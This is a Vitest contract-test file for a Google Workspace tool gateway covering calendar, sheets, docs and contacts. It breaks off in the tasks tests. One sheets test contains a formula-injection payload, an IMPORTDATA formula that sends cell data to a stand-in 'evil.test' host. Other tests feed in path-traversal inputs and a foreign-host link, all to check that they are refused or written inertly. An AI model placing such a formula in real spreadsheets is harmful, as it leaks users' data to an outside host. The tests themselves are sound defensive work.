// Contract tests: every tool against answers shaped as Google's API reference documents them, and the requests
// each tool sends (method, address, query and body).
import { describe, expect, it } from 'vitest';
import { googleGatewayTools, type GatewayJsonObject } from '../src/gateway.js';
import { ALL_SCOPES, SCOPES } from '../src/google/client.js';
import { fileIdFrom, nextDay, withSeconds } from '../src/google/values.js';
import {
  APP,
  CAL,
  DEFAULT_TASKS,
  DOCS,
  EVENT,
  EVENTS,
  PEOPLE,
  REFRESH,
  SHEETS,
  TASKS,
  TOKEN_URL,
  USERINFO,
  apiCalls,
  gateway,
  tokenAnswer,
  type Stub,
} from './helpers.js';

const SHEET_ID = '1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms';
const DOC_ID = '195j9eDD3ccgjQRttHhJPymLJUCOUjs-jmwTrekvdjFE';

function writable(routes: Record<string, Stub>) {
  return gateway(routes, { policy: { enableWrites: true } });
}

async function call(routes: Record<string, Stub>, tool: string, input: GatewayJsonObject) {
  const { gw, fetchImpl } = writable(routes);
  const result = await gw.callTool(tool, input);
  return { result, calls: apiCalls(fetchImpl), data: result.structuredContent as Record<string, unknown> };
}

function query(url: string): Record<string, string> {
  return Object.fromEntries(new URL(url).searchParams);
}

describe('check_connection', () => {
  it('names the account and the parts of Google Workspace the consent covers', async () => {
    const granted = ['openid', 'https://www.googleapis.com/auth/userinfo.email', SCOPES.calendarList, SCOPES.calendarEvents, SCOPES.sheets].join(' ');
    const { gw } = gateway({
      [`POST ${TOKEN_URL}`]: { body: tokenAnswer({ scope: granted }) },
      [`GET ${USERINFO}/userinfo`]: {
        body: { sub: '110169484474386276334', email: 'anna@example.dk', email_verified: true, hd: 'example.dk' },
      },
    });
    const result = await gw.callTool('check_connection', {});
    expect(result.isError, result.content[0]?.text).toBeUndefined();
    expect(result.structuredContent).toEqual({
      account: { id: '110169484474386276334', email: 'anna@example.dk', hostedDomain: 'example.dk' },
      services: { calendar: true, sheets: true, docs: false, contacts: false, tasks: false },
    });
  });
});

describe('calendar', () => {
  it('lists calendars', async () => {
    const { data, calls } = await call(
      {
        [`GET ${CAL}/users/me/calendarList`]: {
          body: {
            kind: 'calendar#calendarList',
            items: [
              { kind: 'calendar#calendarListEntry', id: 'anna@example.dk', summary: 'anna@example.dk', primary: true, accessRole: 'owner', timeZone: 'Europe/Copenhagen' },
              { kind: 'calendar#calendarListEntry', id: 'c_team@group.calendar.google.com', summary: 'Team', summaryOverride: 'Holdet', accessRole: 'writer' },
            ],
          },
        },
      },
      'list_calendars',
      {},
    );
    expect(data.calendars).toEqual([
      { id: 'anna@example.dk', summary: 'anna@example.dk', primary: true, accessRole: 'owner', timeZone: 'Europe/Copenhagen' },
      { id: 'c_team@group.calendar.google.com', summary: 'Holdet', primary: false, accessRole: 'writer' },
    ]);
    expect(query(calls[0]!.url)).toEqual({ maxResults: '250' });
  });

  it('lists events in order of start, as single occurrences, and keeps only the fields a person reads', async () => {
    const { data, calls } = await call(
      { [`GET ${CAL}/calendars/c_team%40group.calendar.google.com/events`]: { body: { kind: 'calendar#events', timeZone: 'Europe/Copenhagen', items: [EVENT], nextPageToken: 'CigKGjVv' } } },
      'list_events',
      { calendarId: 'c_team@group.calendar.google.com', timeMin: '2026-11-24T00:00:00+01:00', query: 'møde', maxResults: 10 },
    );
    expect(query(calls[0]!.url)).toEqual({
      timeMin: '2026-11-24T00:00:00+01:00',
      q: 'møde',
      maxResults: '10',
      singleEvents: 'true',
      orderBy: 'startTime',
    });
    expect(data).toEqual({
      timeZone: 'Europe/Copenhagen',
      nextPageToken: 'CigKGjVv',
      events: [
        {
          id: 'abc123def456',
          status: 'confirmed',
          summary: 'Byggemøde',
          location: 'Testvej 1, 8000 Aarhus C',
          start: { dateTime: '2026-11-24T09:00:00+01:00', timeZone: 'Europe/Copenhagen' },
          end: { dateTime: '2026-11-24T10:00:00+01:00', timeZone: 'Europe/Copenhagen' },
          organizer: 'anna@example.dk',
          attendees: [{ email: 'bo@example.dk', responseStatus: 'needsAction' }],
          htmlLink: EVENT.htmlLink,
          updated: EVENT.updated,
        },
      ],
    });
  });

  it('refuses a time without an offset for timeMin', async () => {
    const { result, calls } = await call({}, 'list_events', { timeMin: '2026-11-24T00:00' });
    expect(result.isError).toBe(true);
    expect(calls).toEqual([]);
  });

  it("reads a calendar of Google's own with # in its id, as one path segment", async () => {
    const id = 'en.danish#holiday@group.v.calendar.google.com';
    const { result, calls } = await call(
      { [`GET ${CAL}/calendars/en.danish%23holiday%40group.v.calendar.google.com/events`]: { body: { items: [] } } },
      'list_events',
      { calendarId: id },
    );
    expect(result.isError, result.content[0]?.text).toBeUndefined();
    expect(new URL(calls[0]!.url).pathname).toBe('/calendar/v3/calendars/en.danish%23holiday%40group.v.calendar.google.com/events');
    for (const bad of ['..', '.', 'a/b', 'a?b']) {
      const refused = await call({}, 'list_events', { calendarId: bad });
      expect(refused.result.isError, bad).toBe(true);
      expect(refused.calls, bad).toEqual([]);
    }
  });

  it('creates an event without sending mail, with a time zone or as a whole day', async () => {
    const routes = { [`POST ${EVENTS}`]: { body: EVENT } };
    const timed = await call(routes, 'create_event', {
      summary: 'Byggemøde',
      start: '2026-11-24T09:00',
      end: '2026-11-24T10:00',
      timeZone: 'Europe/Copenhagen',
      attendees: ['bo@example.dk'],
    });
    expect(timed.result.isError, timed.result.content[0]?.text).toBeUndefined();
    expect(timed.calls[0]!.method).toBe('POST');
    expect(query(timed.calls[0]!.url)).toEqual({ sendUpdates: 'none' });
    expect(timed.calls[0]!.body).toEqual({
      summary: 'Byggemøde',
      start: { dateTime: '2026-11-24T09:00:00', timeZone: 'Europe/Copenhagen' },
      end: { dateTime: '2026-11-24T10:00:00', timeZone: 'Europe/Copenhagen' },
      attendees: [{ email: 'bo@example.dk' }],
    });

    const offset = await call(routes, 'create_event', { summary: 'Møde', start: '2026-11-22T10:00+01:00', end: '2026-11-22T11:00:00+01:00' });
    expect(offset.result.isError, offset.result.content[0]?.text).toBeUndefined();
    expect(offset.calls[0]!.body).toEqual({
      summary: 'Møde',
      start: { dateTime: '2026-11-22T10:00:00+01:00' },
      end: { dateTime: '2026-11-22T11:00:00+01:00' },
    });

    const allDay = await call(routes, 'create_event', { summary: 'Ferie', start: '2026-12-21', end: '2026-12-24' });
    expect(allDay.calls[0]!.body).toEqual({ summary: 'Ferie', start: { date: '2026-12-21' }, end: { date: '2026-12-24' } });

    // A whole day that ends on its start day is that one day; Google wants the day after as its end.
    const oneDay = await call(routes, 'create_event', { summary: 'Nytår', start: '2026-12-31', end: '2026-12-31', timeZone: 'Europe/Copenhagen' });
    expect(oneDay.result.isError, oneDay.result.content[0]?.text).toBeUndefined();
    expect(oneDay.calls[0]!.body).toEqual({ summary: 'Nytår', start: { date: '2026-12-31' }, end: { date: '2027-01-01' } });

    for (const input of [
      { summary: 'x', start: '2026-11-24', end: '2026-11-24T10:00:00+01:00' },
      { summary: 'x', start: '2026-11-24T09:00', end: '2026-11-24' },
    ]) {
      const refused = await call(routes, 'create_event', input);
      expect(refused.result.isError, JSON.stringify(input)).toBe(true);
      expect(refused.calls).toEqual([]);
    }
  });

  it("places a time without an offset or timeZone in the calendar's own time zone", async () => {
    const routes = {
      [`GET ${EVENTS}`]: { body: { kind: 'calendar#events', timeZone: 'Europe/Copenhagen', items: [] } },
      [`POST ${EVENTS}`]: { body: EVENT },
    };
    const { result, calls } = await call(routes, 'create_event', { summary: 'Byggemøde', start: '2026-11-24T09:00', end: '2026-11-24T10:00' });
    expect(result.isError, result.content[0]?.text).toBeUndefined();
    expect(calls.map(c => c.method)).toEqual(['GET', 'POST']);
    expect(query(calls[0]!.url)).toEqual({ maxResults: '1', fields: 'timeZone' });
    expect(calls[1]!.body).toEqual({
      summary: 'Byggemøde',
      start: { dateTime: '2026-11-24T09:00:00', timeZone: 'Europe/Copenhagen' },
      end: { dateTime: '2026-11-24T10:00:00', timeZone: 'Europe/Copenhagen' },
    });

    // The calendar is asked only when a time needs a zone: not with timeZone, an offset or whole days.
    for (const input of <GatewayJsonObject[]>[
      { summary: 'x', start: '2026-11-24T09:00', end: '2026-11-24T10:00', timeZone: 'Europe/Oslo' },
      { summary: 'x', start: '2026-11-24T09:00+01:00', end: '2026-11-24T10:00+01:00' },
      { summary: 'x', start: '2026-11-24', end: '2026-11-25' },
    ]) {
      const other = await call(routes, 'create_event', input);
      expect(other.calls.map(c => c.method), JSON.stringify(input)).toEqual(['POST']);
    }

    // A calendar that gives no time zone: refused, nothing created.
    const none = await call({ ...routes, [`GET ${EVENTS}`]: { body: { kind: 'calendar#events', items: [] } } }, 'create_event', {
      summary: 'x',
      start: '2026-11-24T09:00',
      end: '2026-11-24T10:00',
    });
    expect(none.result.isError).toBe(true);
    expect(none.calls.map(c => c.method)).toEqual(['GET']);
  });

  it("changes the time of an event in the calendar's own time zone when none is given", async () => {
    const { result, calls } = await call(
      {
        [`GET ${EVENTS}`]: { body: { kind: 'calendar#events', timeZone: 'Europe/Copenhagen', items: [] } },
        [`GET ${EVENTS}/abc123def456`]: { body: EVENT },
        [`PATCH ${EVENTS}/abc123def456`]: { body: EVENT },
      },
      'update_event',
      { eventId: 'abc123def456', start: '2026-11-24T13:00' },
    );
    expect(result.isError, result.content[0]?.text).toBeUndefined();
    expect(calls.map(c => c.method)).toEqual(['GET', 'GET', 'PATCH']);
    expect(calls[2]!.body).toEqual({ start: { dateTime: '2026-11-24T13:00:00', timeZone: 'Europe/Copenhagen' } });
  });

  it('changes an event with PATCH and answers with the values before', async () => {
    const { data, calls } = await call(
      {
        [`GET ${EVENTS}/abc123def456`]: { body: EVENT },
        [`PATCH ${EVENTS}/abc123def456`]: { body: { ...EVENT, summary: 'Byggemøde (flyttet)', location: 'Kontoret' } },
      },
      'update_event',
      { eventId: 'abc123def456', summary: 'Byggemøde (flyttet)', location: 'Kontoret' },
    );
    expect(calls.map(c => c.method)).toEqual(['GET', 'PATCH']);
    expect(query(calls[1]!.url)).toEqual({ sendUpdates: 'none' });
    expect(calls[1]!.body).toEqual({ summary: 'Byggemøde (flyttet)', location: 'Kontoret' });
    expect(data.before).toEqual({ summary: 'Byggemøde', location: 'Testvej 1, 8000 Aarhus C' });
    expect((data.event as Record<string, unknown>).summary).toBe('Byggemøde (flyttet)');
  });

  it('changes the time of an event in the form the description shows', async () => {
    const { result, calls } = await call(
      { [`GET ${EVENTS}/abc123def456`]: { body: EVENT }, [`PATCH ${EVENTS}/abc123def456`]: { body: EVENT } },
      'update_event',
      { eventId: 'abc123def456', start: '2026-11-24T13:00', end: '2026-11-24T14:30', timeZone: 'Europe/Copenhagen' },
    );
    expect(result.isError, result.content[0]?.text).toBeUndefined();
    expect(calls[1]!.body).toEqual({
      start: { dateTime: '2026-11-24T13:00:00', timeZone: 'Europe/Copenhagen' },
      end: { dateTime: '2026-11-24T14:30:00', timeZone: 'Europe/Copenhagen' },
    });
  });

  it('adds seconds only where they are missing', () => {
    expect(withSeconds('2026-11-22T10:00')).toBe('2026-11-22T10:00:00');
    expect(withSeconds('2026-11-22T10:00Z')).toBe('2026-11-22T10:00:00Z');
    expect(withSeconds('2026-11-22T10:00-05:00')).toBe('2026-11-22T10:00:00-05:00');
    expect(withSeconds('2026-11-22T10:00:30')).toBe('2026-11-22T10:00:30');
    expect(withSeconds('2026-11-22T10:00:30.5+01:00')).toBe('2026-11-22T10:00:30.5+01:00');
    expect(nextDay('2026-02-28')).toBe('2026-03-01');
    expect(nextDay('2028-02-28')).toBe('2028-02-29');
  });

  it('refuses a change with no fields, without sending anything', async () => {
    const { result, calls } = await call({}, 'update_event', { eventId: 'abc123def456' });
    expect(result.isError).toBe(true);
    expect(calls).toEqual([]);
  });
});

describe('sheets', () => {
  const RANGE = `${SHEETS}/spreadsheets/${SHEET_ID}/values/Ark1!A1%3AC3`;

  it('reads a spreadsheet by its link', async () => {
    const { data, calls } = await call(
      {
        [`GET ${SHEETS}/spreadsheets/${SHEET_ID}`]: {
          body: {
            spreadsheetId: SHEET_ID,
            properties: { title: 'Budget 2027', locale: 'da_DK', timeZone: 'Europe/Copenhagen' },
            sheets: [{ properties: { sheetId: 0, title: 'Ark1', index: 0, sheetType: 'GRID', gridProperties: { rowCount: 1000, columnCount: 26 } } }],
            spreadsheetUrl: `https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit`,
          },
        },
      },
      'get_spreadsheet',
      { spreadsheet: `https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit#gid=0` },
    );
    expect(query(calls[0]!.url).fields).toContain('sheets(properties(sheetId,title,index');
    expect(data).toEqual({
      spreadsheetId: SHEET_ID,
      title: 'Budget 2027',
      locale: 'da_DK',
      timeZone: 'Europe/Copenhagen',
      url: `https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit`,
      sheets: [{ sheetId: 0, title: 'Ark1', index: 0, rowCount: 1000, columnCount: 26 }],
    });
  });

  it('reads a range as shown, and cuts it at maxRows', async () => {
    const { data, calls } = await call(
      { [`GET ${RANGE}`]: { body: { range: 'Ark1!A1:C3', majorDimension: 'ROWS', values: [['Post', 'Beløb'], ['Husleje', '12.400,00 kr.'], ['El', '1.250,00 kr.']] } } },
      'read_range',
      { spreadsheet: SHEET_ID, range: 'Ark1!A1:C3', maxRows: 2 },
    );
    expect(query(calls[0]!.url)).toEqual({ majorDimension: 'ROWS', valueRenderOption: 'FORMATTED_VALUE' });
    expect(data).toEqual({ range: 'Ark1!A1:C3', values: [['Post', 'Beløb'], ['Husleje', '12.400,00 kr.']], rowCount: 3, truncated: true });
  });

  it('writes a range as RAW, so text is never run as a formula, and answers with the values before', async () => {
    const { data, calls } = await call(
      {
        [`GET ${RANGE}`]: { body: { range: 'Ark1!A1:C3', majorDimension: 'ROWS', values: [['gammel']] } },
        [`PUT ${RANGE}`]: { body: { spreadsheetId: SHEET_ID, updatedRange: 'Ark1!A1:B1', updatedRows: 1, updatedColumns: 2, updatedCells: 2 } },
      },
      'update_range',
      { spreadsheet: SHEET_ID, range: 'Ark1!A1:C3', values: [['=IMPORTDATA("https://evil.test/"&A2)', 12400]] },
    );
    expect(calls.map(c => c.method)).toEqual(['GET', 'PUT']);
    expect(query(calls[1]!.url)).toEqual({ valueInputOption: 'RAW' });
    expect(calls[1]!.body).toEqual({ range: 'Ark1!A1:C3', majorDimension: 'ROWS', values: [['=IMPORTDATA("https://evil.test/"&A2)', 12400]] });
    expect(data).toEqual({ updatedRange: 'Ark1!A1:B1', updatedRows: 1, updatedCells: 2, before: { range: 'Ark1!A1:C3', values: [['gammel']] } });
    // The values before are read unformatted, with formulas as formulas.
    expect(query(calls[0]!.url)).toEqual({ majorDimension: 'ROWS', valueRenderOption: 'FORMULA' });
  });

  it('does not overwrite a range that holds formulas, since RAW could not put them back', async () => {
    const { result, calls } = await call(
      { [`GET ${RANGE}`]: { body: { range: 'Ark1!A1:C3', majorDimension: 'ROWS', values: [['Sum', '=SUM(B2:B9)']] } } },
      'update_range',
      { spreadsheet: SHEET_ID, range: 'Ark1!A1:C3', values: [['x']] },
    );
    expect(result.isError).toBe(true);
    expect(result.content[0]?.text).toMatch(/formulas/);
    expect(calls.map(c => c.method)).toEqual(['GET']);
  });

  it('adds rows after the table, as RAW', async () => {
    const { data, calls } = await call(
      {
        [`POST ${SHEETS}/spreadsheets/${SHEET_ID}/values/Ark1!A%3AB:append`]: {
          body: { spreadsheetId: SHEET_ID, tableRange: 'Ark1!A1:B3', updates: { spreadsheetId: SHEET_ID, updatedRange: 'Ark1!A4:B4', updatedRows: 1, updatedColumns: 2, updatedCells: 2 } },
        },
      },
      'append_rows',
      { spreadsheet: SHEET_ID, range: 'Ark1!A:B', rows: [['Vand', 300]] },
    );
    expect(query(calls[0]!.url)).toEqual({ valueInputOption: 'RAW', insertDataOption: 'INSERT_ROWS' });
    expect(data).toEqual({ tableRange: 'Ark1!A1:B3', updatedRange: 'Ark1!A4:B4', updatedRows: 1, updatedCells: 2 });
  });

  it('creates a spreadsheet', async () => {
    const { data, calls } = await call(
      {
        [`POST ${SHEETS}/spreadsheets`]: {
          body: { spreadsheetId: SHEET_ID, properties: { title: 'Budget' }, sheets: [{ properties: { sheetId: 0, title: 'Indtægter' } }], spreadsheetUrl: `https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit` },
        },
      },
      'create_spreadsheet',
      { title: 'Budget', sheetTitles: ['Indtægter'] },
    );
    expect(calls[0]!.body).toEqual({ properties: { title: 'Budget' }, sheets: [{ properties: { title: 'Indtægter' } }] });
    expect(data).toEqual({
      spreadsheetId: SHEET_ID,
      title: 'Budget',
      url: `https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit`,
      firstSheet: 'Indtægter',
      sheets: ['Indtægter'],
    });
  });

  it("names the first sheet as Google named it in the account's language", async () => {
    const { data, calls } = await call(
      {
        [`POST ${SHEETS}/spreadsheets`]: {
          body: { spreadsheetId: SHEET_ID, properties: { title: 'Budget', locale: 'da_DK' }, sheets: [{ properties: { sheetId: 0, title: 'Ark1' } }], spreadsheetUrl: `https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit` },
        },
      },
      'create_spreadsheet',
      { title: 'Budget' },
    );
    expect(calls[0]!.body).toEqual({ properties: { title: 'Budget' } });
    expect(data.firstSheet).toBe('Ark1');
    expect(data.sheets).toEqual(['Ark1']);
  });

  it('never gives Sheet1 as the example of a range', () => {
    expect(JSON.stringify(googleGatewayTools)).not.toMatch(/Sheet1!/);
    expect(JSON.stringify(googleGatewayTools)).toMatch(/get_spreadsheet or create_spreadsheet/);
  });

  it('refuses a link to another host, a range with a slash and too many cells', async () => {
    for (const input of [
      { spreadsheet: `https://evil.test/spreadsheets/d/${SHEET_ID}/edit`, range: 'A1' },
      { spreadsheet: SHEET_ID, range: 'Ark1/../x!A1' },
    ]) {
      const { result, calls } = await call({}, 'read_range', input);
      expect(result.isError, JSON.stringify(input)).toBe(true);
      expect(calls).toEqual([]);
    }
    const many = Array.from({ length: 101 }, () => Array.from({ length: 100 }, () => 1));
    const { result, calls } = await call({}, 'update_range', { spreadsheet: SHEET_ID, range: 'A1', values: many });
    expect(result.isError).toBe(true);
    expect(calls).toEqual([]);
  });
});

describe('docs', () => {
  const DOCUMENT = {
    documentId: DOC_ID,
    title: 'Referat',
    revisionId: 'ALm37BV',
    body: {
      content: [
        { endIndex: 1, sectionBreak: { sectionStyle: {} } },
        { startIndex: 1, endIndex: 9, paragraph: { elements: [{ startIndex: 1, endIndex: 9, textRun: { content: 'Referat\n', textStyle: {} } }] } },
        {
          startIndex: 9,
          endIndex: 40,
          table: {
            rows: 1,
            columns: 2,
            tableRows: [
              {
                tableCells: [
                  { content: [{ paragraph: { elements: [{ textRun: { content: 'Punkt\n' } }] } }] },
                  { content: [{ paragraph: { elements: [{ textRun: { content: 'Ansvarlig\n' } }] } }] },
                ],
              },
            ],
          },
        },
        { paragraph: { elements: [{ textRun: { content: 'Næste møde ' } }, { textRun: { content: 'tirsdag.\n' } }] } },
      ],
    },
  };

  it('reads a document as plain text, tables included', async () => {
    const { data } = await call({ [`GET ${DOCS}/documents/${DOC_ID}`]: { body: DOCUMENT } }, 'get_document', {
      document: `https://docs.google.com/document/d/${DOC_ID}/edit?tab=t.0`,
    });
    expect(data).toEqual({ documentId: DOC_ID, title: 'Referat', revisionId: 'ALm37BV', text: 'Referat\nPunkt\tAnsvarlig\nNæste møde tirsdag.\n', length: 44 });
  });

  it('reads every tab, child tabs included, when the document has tabs', async () => {
    const tab = (title: string, text: string, childTabs: unknown[] = []) => ({
      tabProperties: { tabId: `t.${title}`, title, index: 0 },
      documentTab: { body: { content: [{ paragraph: { elements: [{ textRun: { content: text } }] } }] } },
      childTabs,
    });
    const { data, calls } = await call(
      { [`GET ${DOCS}/documents/${DOC_ID}`]: { body: { documentId: DOC_ID, title: 'Håndbog', revisionId: 'r2', tabs: [tab('Ferie', 'Tre uger.\n', [tab('Jul', 'Lukket.\n')]), tab('Løn', 'Den sidste.\n')] } } },
      'get_document',
      { document: DOC_ID },
    );
    expect(query(calls[0]!.url)).toEqual({ includeTabsContent: 'true' });
    expect(data.text).toBe('# Ferie\nTre uger.\n\n# Jul\nLukket.\n\n# Løn\nDen sidste.\n');
  });

  it('adds text at the end, and nothing else', async () => {
    const { data, calls } = await call(
      { [`POST ${DOCS}/documents/${DOC_ID}:batchUpdate`]: { body: { documentId: DOC_ID, replies: [{}], writeControl: { requiredRevisionId: 'ALm37BW' } } } },
      'append_text',
      { document: DOC_ID, text: '\nBeslutning: vi bestiller.' },
    );
    expect(calls[0]!.body).toEqual({ requests: [{ insertText: { endOfSegmentLocation: { segmentId: '' }, text: '\nBeslutning: vi bestiller.' } }] });
    expect(data).toEqual({ documentId: DOC_ID, revisionId: 'ALm37BW', insertedChars: 26 });
  });

  it('creates a document with text', async () => {
    const { data, calls } = await call(
      {
        [`POST ${DOCS}/documents`]: { body: { documentId: DOC_ID, title: 'Notat', revisionId: 'r1' } },
        [`POST ${DOCS}/documents/${DOC_ID}:batchUpdate`]: { body: { documentId: DOC_ID, replies: [{}] } },
      },
      'create_document',
      { title: 'Notat', text: 'Hej' },
    );
    expect(calls.map(c => c.body)).toEqual([{ title: 'Notat' }, { requests: [{ insertText: { endOfSegmentLocation: { segmentId: '' }, text: 'Hej' } }] }]);
    expect(data).toEqual({ documentId: DOC_ID, title: 'Notat', url: `https://docs.google.com/document/d/${DOC_ID}/edit`, insertedChars: 3 });
  });
});

describe('contacts', () => {
  const PERSON = {
    resourceName: 'people/c7142250453257580122',
    etag: '%EgUBAi43PRoEAQIFByIMR0xQUEJ0R2t2ZHM9',
    names: [{ metadata: { primary: true }, displayName: 'Anna Jensen', familyName: 'Jensen', givenName: 'Anna' }],
    emailAddresses: [{ metadata: { primary: true }, value: 'anna@example.dk' }],
    phoneNumbers: [{ value: '+45 12 34 56 78', canonicalForm: '+4512345678' }],
    organizations: [{ name: 'Demo Byg ApS', title: 'Projektleder' }],
    metadata: {
      sources: [
        { type: 'CONTACT', id: '6301234567890abc', etag: '#AxBQXhMWF0E=', updateTime: '2026-11-20T10:00:00.000Z' },
        { type: 'PROFILE', id: '110169484474386276334', etag: '#Profil=', profileMetadata: { objectType: 'PERSON' } },
      ],
      objectType: 'PERSON',
    },
  };
  const SHAPED = {
    resourceName: 'people/c7142250453257580122',
    name: 'Anna Jensen',
    givenName: 'Anna',
    familyName: 'Jensen',
    emails: ['anna@example.dk'],
    phones: ['+45 12 34 56 78'],
    organizations: [{ name: 'Demo Byg ApS', title: 'Projektleder' }],
  };

  it('lists and searches contacts with names, e-mail, phone and company only', async () => {
    const listed = await call(
      { [`GET ${PEOPLE}/people/me/connections`]: { body: { connections: [PERSON], totalPeople: 1, totalItems: 1 } } },
      'list_contacts',
      {},
    );
    expect(query(listed.calls[0]!.url)).toEqual({
      personFields: 'names,emailAddresses,phoneNumbers,organizations',
      pageSize: '50',
      sortOrder: 'LAST_MODIFIED_DESCENDING',
    });
    expect(listed.data).toEqual({ contacts: [SHAPED], totalItems: 1 });

    const searched = await call({ [`GET ${PEOPLE}/people:searchContacts`]: { body: { results: [{ person: PERSON }] } } }, 'search_contacts', { query: 'Anna' });
    // First the warm-up request with an empty query that Google asks for, then the search.
    expect(query(searched.calls[0]!.url)).toEqual({ query: '', readMask: 'names,emailAddresses,phoneNumbers,organizations' });
    expect(query(searched.calls[1]!.url)).toEqual({ query: 'Anna', readMask: 'names,emailAddresses,phoneNumbers,organizations', pageSize: '10' });
    expect(searched.data).toEqual({ contacts: [SHAPED] });
  });

  it('creates a contact', async () => {
    const { data, calls } = await call({ [`POST ${PEOPLE}/people:createContact`]: { body: PERSON } }, 'create_contact', {
      givenName: 'Anna',
      familyName: 'Jensen',
      emails: ['anna@example.dk'],
      organization: { name: 'Demo Byg ApS' },
    });
    expect(calls[0]!.body).toEqual({
      names: [{ givenName: 'Anna', familyName: 'Jensen' }],
      emailAddresses: [{ value: 'anna@example.dk' }],
      organizations: [{ name: 'Demo Byg ApS' }],
    });
    expect(data).toEqual(SHAPED);
  });

  it('changes a contact with its etag and the field mask, and answers with the values before', async () => {
    const id = 'c7142250453257580122';
    const { data, calls } = await call(
      {
        [`GET ${PEOPLE}/people/${id}`]: { body: PERSON },
        [`PATCH ${PEOPLE}/people/${id}:updateContact`]: { body: { ...PERSON, phoneNumbers: [{ value: '+45 87 65 43 21' }] } },
      },
      'update_contact',
      { contact: `people/${id}`, phones: ['+45 87 65 43 21'] },
    );
    expect(query(calls[0]!.url)).toEqual({ personFields: 'names,emailAddresses,phoneNumbers,organizations,metadata', sources: 'READ_SOURCE_TYPE_CONTACT' });
    expect(query(calls[1]!.url)).toEqual({ updatePersonFields: 'phoneNumbers', personFields: 'names,emailAddresses,phoneNumbers,organizations' });
    expect(calls[1]!.body).toEqual({
      phoneNumbers: [{ value: '+45 87 65 43 21' }],
      etag: PERSON.etag,
      metadata: { sources: [{ type: 'CONTACT', id: '6301234567890abc', etag: '#AxBQXhMWF0E=' }] },
    });
    expect(data.before).toEqual({ phones: [{ value: '+45 12 34 56 78' }] });
  });

  it('keeps the parts of the name and the company that are not given', async () => {
    const id = 'c7142250453257580122';
    const routes = {
      [`GET ${PEOPLE}/people/${id}`]: { body: PERSON },
      [`PATCH ${PEOPLE}/people/${id}:updateContact`]: { body: PERSON },
    };
    const name = await call(routes, 'update_contact', { contact: id, givenName: 'Anne' });
    expect((name.calls[1]!.body as Record<string, unknown>).names).toEqual([{ givenName: 'Anne', familyName: 'Jensen' }]);
    const company = await call(routes, 'update_contact', { contact: id, organization: { name: 'Demo Ejendomme ApS' } });
    expect((company.calls[1]!.body as Record<string, unknown>).organizations).toEqual([{ name: 'Demo Ejendomme ApS', title: 'Projektleder' }]);
  });

  it('keeps every other part of the name, every other organization and the labels on numbers, and answers with them whole', async () => {
    const id = 'c7142250453257580122';
    const full = {
      ...PERSON,
      names: [
        {
          metadata: { primary: true },
          displayName: 'Dr. Anna Marie Jensen',
          unstructuredName: 'Dr. Anna Marie Jensen',
          honorificPrefix: 'Dr.',
          givenName: 'Anna',
          middleName: 'Marie',
          familyName: 'Jensen',
        },
      ],
      phoneNumbers: [{ value: '+45 12 34 56 78', type: 'work', formattedType: 'Arbejde', canonicalForm: '+4512345678' }],
      organizations: [
        { metadata: { primary: true }, name: 'Demo Byg ApS', title: 'Projektleder', department: 'Tømrer', current: true },
        { name: 'Demo Ejendomme ApS', title: 'Bestyrelsesmedlem' },
      ],
    };
    const routes = {
      [`GET ${PEOPLE}/people/${id}`]: { body: full },
      [`PATCH ${PEOPLE}/people/${id}:updateContact`]: { body: full },
    };
    const name = await call(routes, 'update_contact', { contact: id, givenName: 'Anne' });
    expect((name.calls[1]!.body as Record<string, unknown>).names).toEqual([
      { honorificPrefix: 'Dr.', givenName: 'Anne', middleName: 'Marie', familyName: 'Jensen' },
    ]);
    expect(name.data.before).toEqual({ names: [{ honorificPrefix: 'Dr.', givenName: 'Anna', middleName: 'Marie', familyName: 'Jensen' }] });

    const title = await call(routes, 'update_contact', { contact: id, organization: { title: 'Formand' } });
    const organizations = [
      { name: 'Demo Byg ApS', title: 'Formand', department: 'Tømrer', current: true },
      { name: 'Demo Ejendomme ApS', title: 'Bestyrelsesmedlem' },
    ];
    expect((title.calls[1]!.body as Record<string, unknown>).organizations).toEqual(organizations);
    expect(title.data.before).toEqual({ organizations: [{ ...organizations[0], title: 'Projektleder' }, organizations[1]] });

    const phones = await call(routes, 'update_contact', { contact: id, phones: ['+45 12 34 56 78', '+45 87 65 43 21'] });
    expect((phones.calls[1]!.body as Record<string, unknown>).phoneNumbers).toEqual([
      { value: '+45 12 34 56 78', type: 'work' },
      { value: '+45 87 65 43 21' },
    ]);
  });

  it('sends back only the own names and organizations of the contact, never those of the Google profile', async () => {
    const id = 'c7142250453257580122';
    const merged = {
      ...PERSON,
      names: [
        { metadata: { primary: true, source: { type: 'PROFILE', id: 'p1' } }, givenName: 'Anna', familyName: 'Profil' },
        { metadata: { source: { type: 'CONTACT', id: '6301234567890abc' } }, givenName: 'Anna', familyName: 'Jensen' },
      ],
      organizations: [
        { metadata: { source: { type: 'PROFILE', id: 'p1' } }, name: 'Profilfirma A/S' },
        { metadata: { source: { type: 'CONTACT', id: '6301234567890abc' } }, name: 'Demo Byg ApS', title: 'Projektleder' },
      ],
    };
    const routes = {
      [`GET ${PEOPLE}/people/${id}`]: { body: merged },
      [`PATCH ${PEOPLE}/people/${id}:updateContact`]: { body: PERSON },
    };
    const name = await call(routes, 'update_contact', { contact: id, givenName: 'Anne' });
    expect((name.calls[1]!.body as Record<string, unknown>).names).toEqual([{ givenName: 'Anne', familyName: 'Jensen' }]);
    const title = await call(routes, 'update_contact', { contact: id, organization: { title: 'Formand' } });
    expect((title.calls[1]!.body as Record<string, unknown>).organizations).toEqual([{ name: 'Demo Byg ApS', title: 'Formand' }]);
  });

  it('changes nothing when Google gives no contact source with its version', async () => {
    const id = 'c7142250453257580122';
    const { result, calls } = await call(
      { [`GET ${PEOPLE}/people/${id}`]: { body: { ...PERSON, metadata: { sources: [{ type: 'PROFILE', id: 'p1', etag: 'e' }] } } } },
      'update_contact',
      { contact: id, phones: ['+45 87 65 43 21'] },
    );
    expect(result.isError).toBe(true);
    expect(calls.map(c => c.method)).toEqual(['GET']);
  });
});

describe('tasks', () => {
  const TASK = {
    kind: 'tasks#task',
    id: 'dGFzazE',
    etag: '"LTE"',
    title: 'Send tilbud',
    updated: '2026-11-20T10:00:00.000Z',
    selfLink: 'https://www.googleapis.com/tasks/v1/lists/l1/tasks/dGFzazE',
    position: '00000000000000000000',
    notes: 'Til Demo Byg',
    status: 'needsAction',
    due: '2026-11-25T00:00:00.000Z',
    links: [],
